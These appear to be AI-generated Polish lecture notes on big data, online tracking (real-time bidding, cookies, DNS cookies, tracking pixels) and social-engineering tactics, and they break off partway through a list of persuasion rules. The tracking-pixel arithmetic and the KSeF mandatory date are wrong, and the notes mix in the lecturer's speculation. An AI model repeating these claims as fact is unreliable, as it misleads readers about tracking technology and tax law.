# Claude Sonnet 4.5 Thinking - Run 2

Token count: 26867
Word count: 9964
Character count: 74052

---

# Notatka z wykładu: Big Data, bezpieczeństwo danych i zagrożenia w cyfrowym świecie

## Wprowadzenie do problematyki danych w społeczeństwie informacyjnym

Współczesny świat generuje ogromne ilości danych, które są zbierane, analizowane i wykorzystywane przez różne podmioty. Te dane mają wartość ekonomiczną i mogą być wykorzystywane na wiele różnych sposobów, zarówno legalnych, jak i nielegalnych. Wykład koncentrował się na przedstawieniu, w jaki sposób nasze dane są gromadzone, przetwarzane i wykorzystywane, oraz jakie zagrożenia wiążą się z życiem w zglobalizowanym, cyfrowym społeczeństwie.

## Wykorzystanie Big Data w optymalizacji i biznesie

**[Wstaw tutaj slajd: 0__3_.pdf - strona 1]**

Duże ilości danych są dostępne dla firm i instytucji, które mogą je wykorzystywać w różnych celach. Pierwszym przykładem zastosowania jest optymalizacja serwisów internetowych. Firmy zbierają informacje o tym, jak użytkownicy korzystają z ich stron internetowych, analizując takie parametry jak:

- Szybkość ładowania się strony
- Responsywność interfejsu (jak szybko strona reaguje na działania użytkownika)
- Czas, jaki użytkownik spędza na poszczególnych podstronach
- Ścieżki nawigacji (w jakiej kolejności użytkownik przegląda zawartość)
- Miejsca, gdzie użytkownicy opuszczają stronę

Na podstawie tych danych firmy mogą ulepszać swoje serwisy, aby były bardziej przyjazne dla użytkownika i skuteczniejsze w realizacji swoich celów biznesowych.

Drugim istotnym zastosowaniem jest obserwacja mediów społecznościowych i wyszukiwarek internetowych. Firmy analizują, co ludzie piszą o ich produktach lub usługach, jakie mają opinie, jakie są trendy w wyszukiwaniach. To sprzężenie zwrotne służy do:

### Pozycjonowanie produktu przed jego powstaniem

Co szczególnie interesujące, firmy mogą reklamować produkty, które jeszcze fizycznie nie istnieją. W jaki sposób to działa?

1. Firma tworzy reklamę innowacyjnego produktu, którego jeszcze nie wyprodukowano
2. Puszcza tę reklamę w mediach społecznościowych, wyszukiwarkach, na stronach internetowych
3. Zbiera feedback (reakcje) z różnych źródeł
4. Analizuje zainteresowanie produktem w różnych regionach geograficznych
5. Na podstawie tych danych określa:
   - Skalę produkcji (ile sztuk wyprodukować)
   - Cenę produktu w różnych regionach
   - Czy w ogóle warto produkt wyprodukować

To nowoczesne podejście do badania rynku jest znacznie tańsze i szybsze niż tradycyjne metody, takie jak ankiety czy grupy fokusowe.

### Nadzorowanie cyklu życia produktu

Gdy produkt już powstał i trafił do klientów, sprzężenie zwrotne z użytkownikami pozwala nadzorować jego cykl życia. Jest to szczególnie ważne w przypadku produktów zawierających oprogramowanie. Dlaczego?

Oprogramowanie nigdy nie jest w 100% przetestowane. Jeśli firma miałaby przetestować każdą możliwą kombinację działań, każdą możliwą sytuację, w której może znaleźć się oprogramowanie, nigdy by tego oprogramowania nie wydała. Testowanie byłoby nieskończone. Dlatego oprogramowanie jest testowane na pewnym poziomie, który firma uznaje za wystarczający, a następnie trafia do użytkowników.

Niedokładności i podatności, szczególnie te związane z bezpieczeństwem, ujawniają się dopiero w trakcie rzeczywistego użytkowania przez miliony użytkowników w różnych warunkach. Feedback od użytkowników pozwala firmie:

- Wcześniej reagować na krytyczne błędy
- Identyfikować problemy, które użytkownicy faktycznie odczuwają
- Wykrywać błędy związane z degradacją jakości podzespołów (np. bateria, ekran)
- Eliminować błędy powodujące zawieszanie się urządzenia

### Wyszukiwanie według obrazów

Współczesne wyszukiwarki, takie jak Google czy Yandex, oferują możliwość wyszukiwania według zdjęć. Działa to w następujący sposób:

1. Użytkownik przesyła zdjęcie do wyszukiwarki
2. Algorytmy analizują obiekty, kolory, kształty na zdjęciu
3. Wyszukiwarka porównuje to z zaindeksowanymi obrazami w sieci
4. Zwraca podobne obrazy lub informacje o obiektach na zdjęciu

Wszystkie obrazy w internecie są zaindeksowane, pogrupowane według różnych kryteriów i można je przeszukiwać. To otwiera nowe możliwości, ale też nowe zagrożenia dla prywatności.

## Zmiany w systemie podatkowym i gromadzenie danych fiskalnych

Slajd, o którym mówił wykładowca, powstał w latach 2018-2019, ale problematyka gromadzenia danych podatkowych jest aktualna do dziś. Dane gromadzone z różnych obszarów gospodarki wymusiły zmiany w ordynacji podatkowej w Polsce.

### Jednolity Plik Kontrolny (JPK)

Początkowo wprowadzono system Jednolitego Pliku Kontrolnego. JPK to zestaw danych księgowych i podatkowych przekazywanych do organów skarbowych w ujednoliconym formacie elektronicznym. Obejmował on:

- Faktury VAT (sprzedażowe i zakupowe)
- Księgi rachunkowe
- Wyciągi bankowe
- Ewidencję przychodów i rozchodów
- Dane z magazynów (JPK_MAG)
- Dane o ewidencji zakupu i sprzedaży VAT (JPK_VAT)
- Dane o fakturach VAT (JPK_FA)
- Dane z podatkowej księgi przychodów i rozchodów (JPK_PKPIR)
- Dane z ewidencji przychodów (JPK_EWP)
- Sprawozdania finansowe elektroniczne (JPK_SF)

**[Wstaw tutaj slajd: 0__3_.pdf - strona 4]**

Mankamentem JPK było to, że był on wysyłany raz na miesiąc do urzędu skarbowego. Ministerstwo Finansów nie miało możliwości weryfikacji danych w czasie rzeczywistym. Jeśli ktoś chciał oszukiwać, miał cały miesiąc na to, żeby przygotować spójne dane.

### Krajowy System e-Faktur (KSeF)

Od 1 stycznia 2022 roku (dobrowolnie, a od 1 lipca 2024 roku obowiązkowo dla niektórych podmiotów) został wprowadzony Krajowy System e-Faktur. Jest to system, który działa w czasie rzeczywistym. Jak to wygląda w praktyce?

1. Przedsiębiorca wystawia fakturę w swoim systemie księgowym
2. W momencie kliknięcia przycisku "wystaw fakturę", faktura jest natychmiast wysyłana do systemu Ministerstwa Finansów
3. Ministerstwo Finansów nadaje jej unikalny numer identyfikacyjny
4. Faktura jest widoczna dla odbiorcy w systemie KSeF

Jakie są konsekwencje tego rozwiązania?

- Ministerstwo ma możliwość wglądu w faktury w czasie rzeczywistym
- Może zestawiać powiązania między przepływem towarów widocznym na fakturach
- Może wykrywać nieścisłości, np.:
  - Firma A sprzedała firmie B 100 ton cementu
  - Firma B sprzedała firmie C 150 ton cementu
  - Skąd wzięło się dodatkowe 50 ton?
- To powinno uszczelnić system podatkowy

System ten rozbudował się do tego stopnia, że będziemy mieli w miarę uszczelniony system podatkowy, co ma zmniejszyć lukę VAT (różnicę między VAT, który powinien być zebrany, a tym, który faktycznie został zebrany).

### Wizja przyszłości: e-paragon i monetyzacja danych konsumenckich

**[Wstaw tutaj slajd: 0__3_.pdf - strona 5]**

Wykładowca przedstawił scenariusz, który 5-6 lat temu wydawał się futurystyczny, ale teraz zaczyna nabierać realnych kształtów. Wyobraźmy sobie taką sytuację:

Klient A i Klient B kupują czekoladę. Jeden z nich dostaje ją za 6 złotych, drugi za 10 złotych. Różnica wynosi 4 złote. Dlaczego tak się dzieje?

Klient, który dostał czekoladę taniej, mógł być w jakiś sposób uprzywilejowany. Na przykład:
- Ma kartę lojalnościową sklepu
- Zgodził się na przetwarzanie swoich danych
- Udostępnia dane o swoich zakupach

I teraz kluczowy punkt: w styczniu, lutym, marcu i kwietniu (czyli w sezonie rozliczeń podatkowych), klient widzi na swoim koncie informację od Ministerstwa Finansów o rozliczeniu PIT-u (podatku dochodowego od osób fizycznych). Pojawia się tam kwota z tytułu sprzedaży danych osobowych.

Jak to możliwe? Otóż:

1. Klient, kupując produkty w sklepie, generuje paragon elektroniczny (e-paragon)
2. Ten paragon zawiera szczegółowe informacje o zakupach
3. Sklep gromadzi te dane i sprzedaje je firmom zajmującym się Big Data, agencjom marketingowym, producentom
4. Te 4 złote, o które taniej dostał czekoladę, to de facto wynagrodzenie za sprzedaż swoich danych
5. Ministerstwo Finansów uznaje, że skoro klient otrzymał korzyść finansową (4 złote zniżki) w zamian za coś (swoje dane), to jest to transakcja podlegająca opodatkowaniu
6. Klient musi zapłacić podatek od tej transakcji

Dlaczego jest to problematyczne?

- Większość ludzi nie jest świadoma, że ich dane mają wartość rynkową
- Nie negocjują ceny za swoje dane
- Dostają symboliczną zniżkę (4 złote), podczas gdy faktyczna wartość ich danych jest znacznie wyższa
- Dodatkowo muszą zapłacić podatek od tej transakcji

Wykładowca zauważył, że kiedy proponował ten scenariusz 6 lat temu, wydawał się on nierealistyczny. Teraz cena czekolady rzeczywiście wzrosła i zbliża się do tych przewidywanych wartości, a mechanizm e-paragonów jest coraz bardziej zaawansowany.

### E-paragon i walka o dane konsumenckie

Wprowadzanie e-paragonów spotkało się z dużymi tarciami (określenie "duże targi" użyte przez wykładowcę oznacza intensywne negocjacje i konflikty interesów). Dlaczego?

Dane o tym, co kupują klienci, są bezcenne dla:

1. **Banków** - mogą oceniać wiarygodność kredytową klientów na podstawie ich nawyków zakupowych
   - Jeśli ktoś kupuje głównie alkohol i papierosy, bank oceni go jako klienta wyższego ryzyka
   - Jeśli ktoś kupuje zdrową żywność, książki, dba o siebie, bank może zaproponować lepsze warunki kredytu

2. **Marketów i sieci handlowych** - mogą optymalizować:
   - Asortyment (co warto mieć w ofercie)
   - Ceny (komu jaką cenę zaproponować)
   - Lokalizację sklepów (gdzie otwierać nowe placówki)
   - Układy towarów na półkach

3. **Ministerstwa Finansów** - może:
   - Sprzedawać te dane hurtowo dużym firmom technologicznym (Big Tech) z USA
   - Lepiej kontrolować obrót gospodarczy
   - Wykrywać oszustwa podatkowe

4. **Big Techów amerykańskich** (Google, Amazon, Facebook/Meta, Apple, Microsoft):
   - Mogą tworzyć jeszcze bardziej szczegółowe profile użytkowników
   - Mogą lepiej targetować reklamy
   - Mogą przewidywać zachowania konsumentów

Wykładowca podejrzewa, że w grze są ogromne pieniądze związane z tym, kto będzie miał dostęp do tych danych i na jakich warunkach. Kwestia e-paragonów to nie tylko wygoda dla konsumentów czy uszczelnienie systemu podatkowego, ale przede wszystkim walka o dostęp do niezwykle cennego zasobu, jakim są dane o zachowaniach zakupowych milionów ludzi.

Ostateczna uwaga wykładowcy: "Jak to będzie – zobaczymy. Klient pewnie, jak to klient, w 99% nie będzie świadomy". To smutna konstatacja, że większość konsumentów nie zdaje sobie sprawy z wartości swoich danych i tego, w jaki sposób są one wykorzystywane.

## Ewolucja internetu i powstawanie nowych usług

Wykładowca podzielił się swoimi wspomnieniami z początków internetu, aby pokazać, jak dramatycznie zmienił się internet w ciągu ostatnich 30 lat.

### Początki: tekst i Gopher

Na samym początku internetu, w latach 90., dominował tekst. Jednym z pierwszych programów do pobierania plików był Gopher. Gopher to był system informacyjny oparty na menu, działający przed powstaniem World Wide Web (WWW). Umożliwiał:
- Przeglądanie zasobów w postaci hierarchicznego menu
- Pobieranie plików
- Przeglądanie dokumentów tekstowych

Nie było wtedy jeszcze typowej usługi FTP (File Transfer Protocol), która później stała się standardem przesyłania plików.

### Pojawienie się WWW

Po 4-5 latach od popularyzacji internetu pojawiło się WWW (World Wide Web). To spowodowało "ożywienie" - ludzie zobaczyli, że internet może być nie tylko tekstowy, ale też wizualny i interaktywny.

Strony internetowe zaczęły "pączkować" w zakresie nowych funkcjonalności:
- Pojawiły się obrazki
- Potem formularze
- Animacje
- Dźwięki
- Wideo
- Interaktywne elementy

### Powstanie wyspecjalizowanych platform

Te funkcjonalności rozwinęły się tak intensywnie, że zaczęły tworzyć własne byty. Przykład: funkcjonalność "sklep internetowy" początkowo była małym dodatkiem do zwykłej strony firmowej. Z czasem powstały całe platformy e-commerce (Allegro, Amazon, eBay), które są osobnymi firmami, zajmującymi się specjalistycznie tym, co kiedyś było tylko dodatkiem.

To samo stało się z:
- Mediami społecznościowymi (Facebook, Twitter)
- Platformami wideo (YouTube, Vimeo)
- Platformami streamingowymi (Netflix, Spotify)
- Platformami płatniczymi (PayPal, Stripe)

## Real-Time Bidding: jak użytkownicy stają się towarem

**[Wstaw tutaj slajd: 0__3_.pdf - strona 8, 9, 10]**

Jednym z najważniejszych i najbardziej szokujących elementów wykładu było wyjaśnienie, w jaki sposób użytkownicy internetu stają się towarem. Proces ten nazywa się Real-Time Bidding (RTB) - licytacja w czasie rzeczywistym.

### Jak to działa?

Gdy wchodzimy na jakąkolwiek stronę internetową (portal informacyjny, blog, sklep), w tle rozgrywa się coś, czego nie widzimy:

**Krok 1: Identyfikacja użytkownika (około 50 milisekund)**
- Strona zbiera informacje o nas:
  - Identyfikator użytkownika (cookie)
  - Płeć
  - Rok urodzenia
  - Numer IP
  - Lokalizacja geograficzna
  - Zainteresowania
  - Historia przeglądania

**Krok 2: Przekazanie danych do brokera danych (około 50 milisekund)**
Broker danych to firma, która:
- Gromadzi dane o użytkownikach z różnych źródeł
- Tworzy szczegółowe profile użytkowników
- Sprzedaje dostęp do tych profili reklamodawcom

**Krok 3: Aukcja (około 100 milisekund)**
Reklamodawcy określili wcześniej, jaki profil użytkownika ich interesuje. Na przykład:
- Producent pieluch szuka kobiet w wieku 25-35 lat, które ostatnio wyszukiwały informacje o ciąży
- Producent samochodów premium szuka mężczyzn w wieku 40-60 lat o wysokich dochodach
- Sklep sportowy szuka osób, które odwiedzały strony o bieganiu

Teraz następuje licytacja:
- Różne zainteresowane firmy określają, ile są w stanie zapłacić za wyświetlenie swojej reklamy temu konkretnemu użytkownikowi
- Im lepsze dopasowanie profilu użytkownika do oczekiwań reklamodawcy, tym wyższa cena
- Jeśli jest kilku reklamodawców zainteresowanych tym samym profilem, cena rośnie (klasyczna aukcja)

**Krok 4: Wyświetlenie reklamy (około 50 milisekund)**
Wygrywa reklamodawca, który zaoferował najwyższą cenę. Jego reklama zostaje wyświetlona na stronie.

Cały proces trwa około 200 milisekund. Dla komputerów to wystarczająco dużo czasu, żeby przeprowadzić całą aukcję.

### Kwoty i skala

Wykładowca pokazał na slajdzie przykładową kwotę: $0.005 (5 tysięcznych dolara, czyli około 2 grosze). To niewielka kwota, ale:
- Strona może mieć miliony odwiedzin dziennie
- Użytkownik może zobaczyć kilka reklam na jednej stronie
- To daje znaczące przychody

Przykładowe wyliczenie:
- 1 milion wyświetleń dziennie
- Średnia cena za wyświetlenie: $0.005
- Dzienny przychód: $5,000
- Miesięczny przychód: $150,000

### Rola ciasteczek (cookies)

Cały ten system nie mógłby działać bez ciasteczek. Ciasteczka to małe pliki tekstowe zapisywane na naszym urządzeniu przez strony internetowe. Zawierają one:
- Identyfikator użytkownika
- Historię odwiedzonych stron
- Preferencje użytkownika
- Czas spędzony na stronie
- Kliknięcia

**[Wstaw tutaj slajd: 0__3_.pdf - strona 13]**

### Zalecenia wykładowcy dotyczące ciasteczek

Wykładowca zalecał:
1. Regularnie czyścić ciasteczka w przeglądarce
2. Nie mieć otwartych wielu kart jednocześnie (ciasteczka mogą "rozmawiać" między sobą)
3. Po zamknięciu przeglądarki wyczyścić ciasteczka
4. Używać trybu prywatnego/incognito, gdy to możliwe
5. Rozważyć używanie rozszerzeń blokujących ciasteczka (choć to może uniemożliwić korzystanie z niektórych stron)

Dlaczego to ważne? Ponieważ podmioty operujące na różnych stronach mogą wymieniać się danymi między sobą. Jeśli mamy otwarte karty z:
- Facebookiem
- Sklepem internetowym
- Portalem informacyjnym

To Facebook może dowiedzieć się, co przeglądaliśmy w sklepie, a sklep może dowiedzieć się, co czytaliśmy na portalu informacyjnym. To wszystko dzięki ciasteczkom, które "śledzą" nas w internecie.

## Ciasteczka w HTTP - szczegóły techniczne

Dla osób zainteresowanych szczegółami technicznymi, wykładowca wspomniał o RFC 2965 (Request for Comments 2965), który opisuje używanie ciasteczek w usługach HTTP (Hypertext Transfer Protocol - protokół przesyłania hipertekstu).

RFC to dokument techniczny opisujący standardy internetowe. RFC 2965 szczegółowo wyjaśnia:
- Jak ciasteczka są tworzone
- Jak są przesyłane między przeglądarką a serwerem
- Jakie mają atrybuty (ważność, domena, ścieżka itp.)
- Jakie są zasady bezpieczeństwa

Wykładowca zasugerował, że może to być ciekawy temat pracy dyplomowej - szczegółowa analiza wykorzystania ciasteczek w kontekście prywatności i bezpieczeństwa.

## Ciasteczka DNS - bardziej zaawansowane śledzenie

**[Wstaw tutaj slajd: 0__3_.pdf - strona 14, 15]**

Większość ludzi myśli, że ciasteczka to tylko domena HTTP (stron internetowych). To nieprawda. Ciasteczka mogą być osadzane również w DNS (Domain Name System).

### Czym jest DNS?

DNS to system tłumaczący nazwy domenowe (np. www.google.com) na adresy IP (np. 142.250.185.46). Gdy wpisujesz nazwę strony w przeglądarce:

1. Twoja przeglądarka wysyła zapytanie do serwera DNS: "Jaki jest adres IP dla www.google.com?"
2. Serwer DNS odpowiada: "142.250.185.46"
3. Twoja przeglądarka łączy się z tym adresem IP

### DNS Cookies

Co zaskakujące, również w komunikacji DNS mogą być osadzane ciasteczka. Wykładowca pokazał przykład z programu Wireshark (narzędzie do analizy ruchu sieciowego), gdzie widać było:

- Zapytanie DNS zawierające długi ciąg binarny (ciasteczko)
- Ten ciąg jest unikalnym identyfikatorem
- Pozwala śledzić, jakie domeny odwiedzamy, nawet jeśli blokujemy ciasteczka HTTP

To oznacza, że nawet jeśli:
- Używamy trybu prywatnego w przeglądarce
- Blokujemy ciasteczka HTTP
- Używamy VPN

Nadal możemy być śledzeni przez ciasteczka DNS, jeśli nie używamy szyfrowanego DNS (DNS over HTTPS lub DNS over TLS).

## Trackery wizualne: piksel szpiegujący

**[Wstaw tutaj slajd: 0__3_.pdf - strona 16]**

Firmy są tak zdeterminowane, żeby zbierać dane o użytkownikach, że osadzają na stronach niezależne obiekty śledz��ce. Jednym z najbardziej podstępnych jest "piksel szpiegujący" (tracking pixel).

### Czym jest piksel szpiegujący?

To obrazek o rozmiarze 1 piksel na 1 piksel. Jest tak mały, że jest niewidoczny dla ludzkiego oka. Najczęściej jest to plik GIF w standardzie 89a, zawierający 44 bajty danych.

### Jak to działa?

1. Strona internetowa zawiera w swoim kodzie odniesienie do tego piksela, który jest hostowany na serwerze firmy śledzącej
2. Gdy użytkownik wczytuje stronę, jego przeglądarka wysyła zapytanie o ten piksel do serwera firmy śledzącej
3. Firma śledząca rejestruje:
   - Adres IP użytkownika
   - Czas odwiedzin
   - Adres strony, na której użytkownik się znajduje
   - Typ przeglądarki i systemu operacyjnego

### Matematyka pikseli szpiegujących

44 bajty = 44 × 8 bitów = 352 bity informacji

To oznacza, że jeden piksel może zawierać identyfikator dla 2^352 różnych stron internetowych. To liczba większa niż liczba atomów we wszechświecie. W praktyce oznacza to, że można przypisać unikalny identyfikator każdej możliwej stronie internetowej i nadal zostanie miejsce.

### Przykład z Niebezpiecznika

Wykładowca przeanalizował stronę Niebezpiecznik.pl (polski portal o bezpieczeństwie IT). Co ironiczne, Niebezpiecznik często pisze o zagrożeniach dla prywatności, ale sam używa pikseli szpiegujących na swojej stronie. Wykładowca znalazł GIF 1×1 piksel osadzony w kodzie strony.

To pokazuje, jak powszechna jest praktyka śledzenia użytkowników - nawet strony, które powinny być świadome zagrożeń dla prywatności, wykorzystują te techniki (prawdopodobnie w celach analitycznych lub zarabiania na reklamach).

### Zastosowanie wielu pikseli

Gdyby użyć dwóch pikseli, można by:
- Pierwszy piksel identyfikowałby konkretną stronę internetową
- Drugi piksel identyfikowałby konkretną podstronę lub sekcję

To pozwoliłoby śledzić nie tylko, że użytkownik odwiedził jakąś stronę, ale też:
- Które części strony przejrzał
- W jakiej kolejności
- Ile czasu spędził na każdej sekcji
- Które produkty go zainteresowały

Wszystko to przy użyciu niewidocznych pikseli.

## Wywiad gospodarczy oparty na Big Data

Dlaczego wykładowca tak szczegółowo omawia metody śledzenia użytkowników? Ponieważ ma to zastosowanie nie tylko w reklamie, ale też w wywiadzie gospodarczym.

### Tradycyjny wywiad gospodarczy

Tradycyjnie, jeśli firma chciała dowiedzieć się, nad czym pracują konkurenci:
- Musiała wysłać szpiega (np. pod przykrywką jako pracownika sprzątającego)
- Ten szpieg musiał zdobyć zaufanie
- Musiał wyciągnąć informacje z pracowników
- Musiał wykraść dokumenty
- To było drogie, ryzykowne i czasochłonne

### Nowoczesny wywiad gospodarczy

Obecnie można to zrobić znacznie taniej i skuteczniej:

1. Zakupić hurtową ilość danych o użytkownikach internetu od brokerów danych
2. Zidentyfikować pracowników konkurencyjnej firmy (np. przez LinkedIn, profile społecznościowe)
3. Przeanalizować, czego pracownicy szukają w internecie:
   - Jakie technologie ich interesują
   - Jakie komponenty wyszukują
   - Jakie patenty czytają
   - Na jakich konferencjach są
   - Z jakimi ekspertami się kontaktują

4. Na podstawie tych danych odtworzyć, nad jakimi projektami pracuje firma

### Przykład praktyczny

Wyobraźmy sobie, że pracownicy firmy X nagle zaczynają:
- Wyszukiwać informacje o technologii baterii litowo-siarkowych
- Czytać artykuły o szybkim ładowaniu
- Odwiedzać strony dostawców specjalistycznych komponentów
- Uczestniczyć w konferencjach o pojazdach elektrycznych

Analityk wywiadu gospodarczego może z tego wywnioskować, że firma X prawdopodobnie pracuje nad nowym samochodem elektrycznym z innowacyjną baterią.

To wszystko bez wysyłania szpiegów, bez kradzieży dokumentów, bez łamania prawa. Wystarczy analiza publicznie dostępnych (choć nie zawsze legalnie zebranych) danych.

Wykładowca zasugerował, że to świetny pomysł na biznes dla absolwentów informatyki - założenie firmy zajmującej się wywiadem gospodarczym opartym na Big Data.

## Trackery na stronach rządowych i publicznych

**[Wstaw tutaj slajd: 0__3_.pdf - strona 17, 18]**

Jednym z najbardziej kontrowersyjnych elementów wykładu było ujawnienie, że strony publiczne, finansowane z pieniędzy podatników, również śledz�� swoich użytkowników i przekazują dane prywatnym firmom.

### Raport Cookiebot z 2019 roku

W 2019 roku powstał raport (wykładowca nie był pewien, czy jest jeszcze dostępny pod pierwotnym adresem) analizujący strony rządowe i publiczne w różnych krajach europejskich. Inicjatorem była prawdopodobnie Francja.

Raport przeanalizował strony w:
- Francji
- Włoszech
- Wielkiej Brytanii
- Hiszpanii
- Niemczech
- Irlandii
- I wielu innych

Z Polski, ponieważ nikt z Polski nie uczestniczył w tworzeniu raportu, przeanalizowano tylko dwa serwisy. Wykładowca podkreślił, że to nie oznacza, że w Polsce problem jest mniejszy - po prostu nikt tego nie zbadał.

### Jakie trackery znaleziono?

Na slajdzie przedstawiono długą listę firm, których trackery były obecne na stronach rządowych i publicznych. Firmy te to głównie amerykańskie giganty technologiczne:
- Google (Analytics, DoubleClick)
- Facebook
- Adobe
- Microsoft
- I setki innych

### Dlaczego to problematyczne?

1. **Podwójne finansowanie**: Obywatele płacą podatki na utrzymanie tych stron, a następnie ich dane są sprzedawane prywatnym firmom, które na tym zarabiają.

2. **Brak zgody**: Użytkownicy nie są informowani (lub informacja jest ukryta w długich regulaminach), że ich dane będą przekazywane firmom trzecim.

3. **Wrażliwe informacje**: Strony rządowe często zawierają wrażliwe informacje. Raport ujawnił, że trackery były obecne na stronach dotyczących:
   - HIV (informacje o tym, że ktoś szuka informacji o HIV, mogą sugerować, że jest zakażony)
   - Ciąży (informacje o planowaniu rodziny, przerwaniu ciąży)
   - Chorób psychicznych (depresja, lęki, schizofrenia)
   - Alkoholizmu (poszukiwanie pomocy w walce z uzależnieniem)
   - Raka (poszukiwanie informacji o leczeniu)

Jeśli ktoś odwiedza stronę rządową o leczeniu HIV, a na tej stronie są trackery Google i Facebooka, to te firmy dowiadują się, że ten użytkownik interesuje się tematem HIV. Ta informacja może być później wykorzystana do:
- Targetowania reklam (np. reklam leków)
- Sprzedaży danych firmom ubezpieczeniowym (które mogą podnieść składki)
- Dyskryminacji (np. przy rekrutacji do pracy)

### Nieświadomość użytkowników

Wykładowca podkreślił, że w 99% użytkownicy nie są świadomi tego, że są śledzeni. Gdy wchodzą na stronę rządową, ufają jej, że ich dane są bezpieczne. Nie spodziewają się, że ich aktywność będzie monitorowana przez prywatne firmy amerykańskie.

### Walka o dane

Wykładowca zasugerował, że "nasza ziemia się skurczyła bardzo i dostęp jest już bardzo prosty", co oznacza, że dane europejskich obywateli są łatwo dostępne dla firm amerykańskich. Unia Europejska i poszczególne kraje próbują walczyć z Big Techami o kontrolę nad danymi swoich obywateli, ale na razie z ograniczonym skutkiem.

Europa jest "złożem złota XXI wieku" (danymi), a Big Techy chcą to złoże jak najtaniej wyeksploatować. Dlatego lobbing tych firm jest tak intensywny, a przepisy o ochronie danych (jak RODO) spotykają się z takim oporem.

## Socjotechnika i inżynieria społeczna

Po omówieniu technicznych aspektów gromadzenia danych, wykładowca przeszedł do tematu, jak te dane mogą być wykorzystane do manipulacji ludźmi. Ten temat nazywa się socjotechniką lub inżynierią społeczną.

### Co to jest socjotechnika?

Socjotechnika to zbiór technik manipulacji psychologicznej mających na celu nakłonienie ludzi do:
- Ujawnienia poufnych informacji
- Wykonania określonych działań
- Podjęcia decyzji korzystnych dla manipulatora

Ważne: socjotechnika nie jest nowym zjawiskiem. Istniała zawsze. To, co się zmieniło, to kanały komunikacji:

**Lata 90.**: Oszustwa pocztowe (listy w fizycznych skrzynkach pocztowych)
**Lata 2000.**: Oszustwa mailowe (phishing)
**Lata 2010.**: Oszustwa przez telefon (vishing - voice phishing)
**Przyszłość**: Oszustwa wideo w czasie rzeczywistym (deepfakes)

### Przykład ataku pocztowego

**[Wstaw tutaj slajd: 0__3_.pdf - strona 19, 20]**

Wykładowca pokazał przykład pisma z kancelarii "Lex Superior", które rzekomo dotyczyło naruszenia praw autorskich przez użycie sieci BitTorrent.

Analiza tego pisma pokazuje klasyczne techniki socjotechniczne:

1. **Presja czasowa**: "Należy uiścić zapłatę w terminie 7 dni"
   - Celem jest, żebyśmy nie mieli czasu na zastanowienie się i zweryfikowanie informacji
   - Pod presją czasu ludzie podejmują pochopne decyzje

2. **Dźwiękonaśladowcza nazwa**: "Kancelaria Prawa Własności Intelektualnej LEX SUPERIOR SP. Z O.O."
   - Brzmi poważnie i profesjonalnie
   - W rzeczywistości to zwykła spółka z o.o., która może sprzedawać pietruszkę na rynku
   - Nie ma żadnego specjalnego statusu prawnego

3. **Odwołanie do autorytetu**: Sygnatura akt z Komendy Miejskiej Policji w Olsztynie (sygn. akt 1 Ds. 1180/14)
   - Wykładowca sprawdził - ta sygnatura rzeczywiście istnieje
   - Komenda faktycznie prowadziła dochodzenie dotyczące sieci BitTorrent
   - Ale czy to dochodzenie dotyczyło akurat tego użytkownika?

4. **Wykorzystanie podatności technologicznej**: BitTorrent
   - Sieć BitTorrent działa dwukierunkowo
   - Gdy ściągamy plik, jednocześnie udostępniamy go innym
   - Ściąganie może być legalne, ale udostępnianie już niekoniecznie
   - Firma celowo udostępniła plik, a potem zgłosiła to na policję

5. **Wykorzystanie procedur prawnych**: 
   - Policja musiała przeprowadzić dochodzenie zgodnie z prawem
   - W toku dochodzenia zgromadzona została lista adresów IP, z których pobierano plik
   - Te adresy trafiły do akt, do których dostęp ma również zgłaszający (czyli firma)
   - Firma dostała gotową listę potencjalnych "klientów"

6. **Załączony czek**: Pismo zawierało gotowy czek do wypełnienia
   - Żeby było jak najłatwiej zapłacić
   - Żeby nie było czasu na zastanowienie

### Przejście na kanał telefoniczny

Współcześnie te same techniki są stosowane przez telefon. Różnica: presja czasowa jest jeszcze większa. Gdy ktoś dzwoni i mówi "mówię z banku, musimy natychmiast zablokować panu konto, bo ktoś próbuje je włamać", to:
- Nie mamy czasu na sprawdzenie, czy to prawda
- Jesteśmy wytrąceni z równowagi emocjonalnej
- Działamy pod wpływem strachu i presji

### Przyszłość: deepfakes wideo

Wykładowca wspomniał o reklamach z Martą Manowską (polska prezenterka telewizyjna), gdzie jej wizerunek został wykorzystany bez zgody w oszukańczych reklamach. To zapowiedź przyszłości, gdzie:
- Oszuści będą dzwonić do nas przez wideo
- Będziemy widzieli na ekranie twarz naszej córki/syna/rodzica
- W rzeczywistości będzie to komputer generujący obraz w czasie rzeczywistym
- Głos również będzie wygenerowany (AI może już teraz naśladować głosy)

Technologia do tego już istnieje. Karty graficzne są wystarczająco wydajne, żeby w czasie rzeczywistym:
- Nakładać twarz jednej osoby na drugą
- Synchronizować ruchy ust z mową
- Naśladować mimikę i gesty

## Fundamentalne reguły socjotechniczne

**[Wstaw tutaj slajd: 0__3_.pdf - strona 21]**

Wykładowca przedstawił siedem fundamentalnych reguł psychologicznych wykorzystywanych w socjotechnice. Te reguły działają, ponieważ są wbudowane w naszą psychologię. Nie jesteśmy na nie odporni - możemy tylko podnieść swoją świadomość i być czujnymi.

### 1. Reguła wzajemności

**Definicja**: Mówimy o tym, że w odpowiedzi na dobro (pomoc, wsparcie, podarunek) otrzymane od kogoś, czujemy natychmiastową i nieodpartą chęć odwdzięczenia się.

**Przykład**: Promocje w marketach, gdzie rozdają darmowe próbki produktów.
- Dostajemy kawałek sera do spróbowania
- Czujemy się zobowiązani do zakupu tego sera
- Nawet jeśli nie był nam potrzebny

**Mechanizm biologiczny**: Jest to związane z dopaminą (neurotransmiter związany z uczuciem przyjemności i nagrody). Gdy dostajemy coś "za darmo", mózg uwalnia dopaminę, co sprawia nam przyjemność. Następnie czujemy wewnętrzny przymus, żeby się odwdzięczyć.

**Obrona**: Wykładowca radził, żeby gdy już wyciągniemy rękę po darmową próbkę, natychmiast przypomnieć sobie o tej regule i wycofać rękę. Trudne, ale możliwe.

### 2. Reguła konsekwencji

**Definicja**: My, angażując się w coś, będziemy dążyć do realizacji zamierzonego celu. Impuls aktywujący jest bardzo niebezpieczny.

**Wyjaśnienie**: Gdy już podjęliśmy jakieś działanie, trudno nam się z niego wycofać. Dotyczy to szczególnie sytuacji, gdy:
- Publicznie ogłosiliśmy swój cel
- Zainwestowaliśmy czas lub pieniądze
- Opowiedzieliśmy o tym innym

**Przykład**: 
- Zaczynamy wypełniać długi formularz online
- Po 10 minutach docieramy do strony, która prosi o podanie numeru karty kredytowej
- Myślimy: "szkoda mi tych 10 minut, już dokończę"
- I podajemy dane karty, choć normalnie byśmy tego nie zrobili

